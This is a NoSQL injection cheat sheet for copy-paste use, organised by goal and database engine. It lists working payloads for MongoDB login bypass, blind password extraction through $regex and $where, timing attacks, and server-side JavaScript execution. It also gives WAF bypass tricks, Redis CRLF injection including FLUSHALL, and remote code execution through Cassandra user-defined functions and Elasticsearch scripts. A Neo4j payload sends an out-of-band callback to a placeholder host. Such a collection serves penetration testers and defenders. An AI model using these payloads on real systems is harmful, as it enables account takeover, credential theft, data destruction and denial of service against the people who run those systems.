# Payloads & Cheat Sheet

Copy-paste library, organized **by goal** then **by engine/form**. Replace `‹…›`
placeholders and keep actions non-destructive on live targets. Every operator payload is
given in both **JSON body** and **query-string/form** form where applicable. Legend:
`‹…›` placeholder · `★` high-signal.

---

## 0. Detection / coercion probes (do these first)

```
# bracket-coercion (URL / form)
username[$ne]=invalid                     price[$gt]=0            user[$exists]=true

# JSON operator object
{"username":{"$ne":"invalid"},"password":"x"}

# syntax metachars (string context)
'   "   `   \   ;   {   }   $Foo   $where

# $where JS evaluation toggle
{"username":"wiener","password":"peter","$where":"0"}      (no match)
{"username":"wiener","password":"peter","$where":"1"}      (match → JS live)
```

---

## 1. Authentication bypass (MongoDB)

**JSON body:**
```json
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$ne":"foo"},"password":{"$ne":"bar"}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$gt":undefined},"password":{"$gt":undefined}}
{"username":"admin","password":{"$ne":"wrong"}}
{"username":"admin","password":{"$gt":""}}
{"username":"admin","password":{"$regex":".*"}}
{"username":{"$in":["admin","administrator","root","superadmin"]},"password":{"$gt":""}}
{"username":{"$regex":"^admin"},"password":{"$gt":""}}
```

**Query-string / form:**
```
username[$ne]=invalid&password[$ne]=invalid
username[$gt]=&password[$gt]=
login[$regex]=^adm&pass[$ne]=x
login[$gt]=admin&login[$lt]=test&pass[$ne]=x
login[$nin][]=admin&login[$nin][]=guest&pass[$ne]=x
```

**Syntax / string-context:**
```
admin' || '1'=='1
' || 'a'=='a
admin'%00
admin'--                 (Cassandra CQL / Neo4j Cypher)
```

---

## 2. Match-all / filter widening

```json
{"‹field›":{"$ne":null}}        {"‹field›":{"$gt":""}}        {"‹field›":{"$regex":".*"}}
{"‹field›":{"$exists":true}}    {"price":{"$gt":0}}          {"‹field›":{"$nin":[]}}
```
```
‹field›[$ne]=none        ‹field›[$regex]=.*        ‹field›[$exists]=true
```

---

## 3. Blind extraction via `$regex` (char-by-char)

```json
{"username":"admin","password":{"$regex":"^a"}}
{"username":"admin","password":{"$regex":"^ad"}}
{"username":"admin","password":{"$regex":"^adm"}}
{"username":"admin","password":{"$regex":"^admin$"}}      (exact-match confirm)
```
```
# prefix walk
username[$ne]=x&password[$regex]=^a
username[$ne]=x&password[$regex]=md.*
# length discovery
password[$regex]=^.{8}$          password[$regex]=.{3}
```
⚑ Brute charset must exclude regex metachars: `* + . ? | ^ $ ( ) [ ] { } \`.

---

## 4. Blind extraction via `$where` (JavaScript)

```json
{"$where":"this.password[0]=='a'"}
```
```
admin' && this.password[0]=='a' || 'a'=='b
admin' && this.password.charCodeAt(0)>77 || 'a'=='b        (binary search)
admin' && this.password.match(/^abc/) || 'a'=='b
admin' && this.password.length==8 || 'a'=='b
' && 0 && 'x            (FALSE baseline)      ' && 1 && 'x            (TRUE baseline)
```

---

## 5. Field / schema enumeration

```json
{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}        (1st field, 1st char 'a')
{"$where":"Object.keys(this)[1].match('^.{0}p.*')"}
{"‹field›":{"$type":"string"}}       {"‹field›":{"$type":"array"}}
```
```
' && Object.keys(this).length==5 || 'a'=='b
admin' && this.isAdmin!=undefined || 'a'=='b
user[$exists]=true
```

---

## 6. Timing (blind, no differential)

```json
{"$where":"sleep(5000)"}
{"$where":"sleep(3000)||true"}
```
```
admin'+function(x){if(x.password[0]==='a'){sleep(5000)};}(this)+'
admin'+function(x){var t=new Date(new Date().getTime()+5000);while((x.password[0]==='a')&&t>new Date()){};}(this)+'
```

---

## 7. Server-side JS execution / aggregation

```json
{"$where":"return true"}
{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}
{"$group":{"_id":null,"v":{"$accumulator":{"init":"function(){return 0}","accumulate":"function(s,x){return s}","accumulateArgs":[],"merge":"function(a,b){return a}","lang":"js"}}}}
```
```js
db.col.mapReduce("function(){emit(1,this)}","function(k,v){return v}",{out:"o"})
db.eval("function(){return 1}")        // legacy (<4.2); RCE where present
```
Cross-collection exfil (aggregation):
```json
[{"$lookup":{"from":"users","localField":"x","foreignField":"x","as":"u"}},
 {"$unwind":"$u"},{"$project":{"_id":0,"u.username":1,"u.password":1}}]
```
DoS (own instance only):
```json
{"$where":"while(true){}"}
```

---

## 8. WAF / sanitizer bypass variants

```json
{"username":"admin","username":{"$ne":null}}            // duplicate key, last wins
{"user":{"name":{"$ne":null}}}                          // nested operator
{"username":{"$ne":null}}                          // unicode-escaped $
{"username":{"$not":{"$eq":null}},"password":{"$gt":""}}// operator swap
{"$expr":{"$eq":[1,1]}}                                 // $expr when $where blocked
```
```
username%5B%24ne%5D=invalid                             // url-encoded brackets/$
username%255B%2524ne%255D=invalid                       // double-encoded
# content-type flip
Content-Type: text/plain  +  {"username":{"$ne":null}}
```
JS keyword obfuscation:
```js
this['pass'+'word'][0]=='a'
this[String.fromCharCode(112,97,115,115,119,111,114,100)]
```

---

## 9. Other engines

**CouchDB (Mango `_find`):**
```json
POST /‹db›/_find  {"selector":{"password":{"$gt":null}},"limit":100}
POST /‹db›/_find  {"selector":{"$or":[{"user":"admin"},{"_id":{"$gt":null}}]}}
GET  /‹db›/_all_docs?include_docs=true
```

**Redis (CRLF / Lua):**
```
key\r\nCONFIG SET dir /var/www/html\r\n          (CRLF command injection)
foo%0d%0aFLUSHALL%0d%0a
EVAL "return redis.call('GET',KEYS[1])" 1 ‹key›  (Lua)
```

**Cassandra (CQL):**
```sql
admin'--
' OR 1=1 ALLOW FILTERING--
CREATE FUNCTION x(i int) RETURNS NULL ON NULL INPUT RETURNS int LANGUAGE java AS 'Runtime.getRuntime().exec("id"); return i;';   -- UDF RCE (CVE-2021-44521)
```

**Elasticsearch (Lucene / script):**
```
q=*:*                                            (Lucene match-all widening)
```
```json
{"query":{"match_all":{}},"sort":{"_script":{"type":"number","script":{"lang":"painless","source":"Runtime.getRuntime().exec('id');0"}}}}
```

**Neo4j (Cypher / APOC):**
```cypher
' RETURN 1 AS x UNION CALL dbms.components() YIELD name RETURN name AS x//
' CALL apoc.load.jsonParams('http://‹ID›.oast.site',{},null) YIELD value RETURN 1//
```

---

## 10. GraphQL / REST passthrough (→ `../graphql`)

```json
{"query":"query($f:JSON){users(filter:$f){email}}","variables":{"f":{"password":{"$ne":null}}}}
{"query":"query($f:JSON){login(filter:$f){token}}","variables":{"f":{"user":"admin","pass":{"$gt":""}}}}
{"query":"query($f:JSON){notes(filter:$f){body}}","variables":{"f":{"$where":"sleep(3000)||true"}}}
```

> Pick the smallest payload that flips the logic, confirm the behaviour change after any
> bypass, and keep every extraction/DoS/RCE demonstration on your own test accounts and
> instances, with OOB routed to your own collaborator host.
